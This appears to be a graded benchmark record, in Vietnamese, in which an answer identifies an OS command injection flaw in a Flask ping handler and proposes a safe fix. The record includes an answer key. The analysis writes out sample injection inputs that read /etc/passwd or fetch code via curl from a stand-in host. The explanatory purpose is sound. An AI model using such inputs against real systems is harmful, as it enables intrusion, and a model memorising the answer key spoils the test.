# code_py_cmdi [code] · ĐÚNG · [('cwe', True), ('dong', True)]

Đáp án chuẩn: ['77', '10']

## Câu trả lời

## Phân tích

**Dòng 7:** `host` lấy trực tiếp từ query string (`request.args.get`) — hoàn toàn do người dùng điều khiển, không qua kiểm tra whitelist.

**Dòng 8-9:** Việc chỉ kiểm tra độ dài (≤ 64 ký tự) **không phải là biện pháp phòng vệ** cho command injection — kẻ tấn công chỉ cần dùng chuỗi ngắn như `; cat /etc/passwd` hoặc `$(curl evil.sh)` hay backtick, đều nằm dưới 64 ký tự.

**Dòng 10:** Chuỗi người dùng được nối thẳng vào lệnh và thực thi với `shell=True`:

```python
subprocess.check_output("ping -c 1 " + host, shell=True, ...)
```

Vì có shell trung gian, các ký tự meta (`;`, `|`, `&&`, `` ` ``, `$( )`, `\n`, `>`) đều được giải thích → kẻ tấn công thực thi tùy ý lệnh hệ thống với quyền của tiến trình Flask. Đây là **OS Command Injection** (không phải path traversal hay SQLi).

**Cách sửa đúng:**
```python
import re, subprocess, ipaddress

if not re.fullmatch(r"[A-Za-z0-9\.\-]{1,64}", host):
    return "invalid host", 400

out = subprocess.check_output(["ping", "-c", "1", "--", host], timeout=5)
```
Dùng dạng list arguments (bỏ `shell=True`) + kiểm tra bằng regex/`ipaddress` để chỉ chấp nhận hostname/IP hợp lệ.

**CWE phù hợp nhất:** CWE-78 (Improper Neutralization of Special Elements used in an OS Command).

ĐÁP ÁN: CWE-78; dòng 10

<details><summary>Phần suy nghĩ</summary>

The code builds a shell command with user input and shell=True → OS command injection, CWE-78. Line 10.

The length check is not a mitigation. So answer: CWE-78; line 10.

</details>
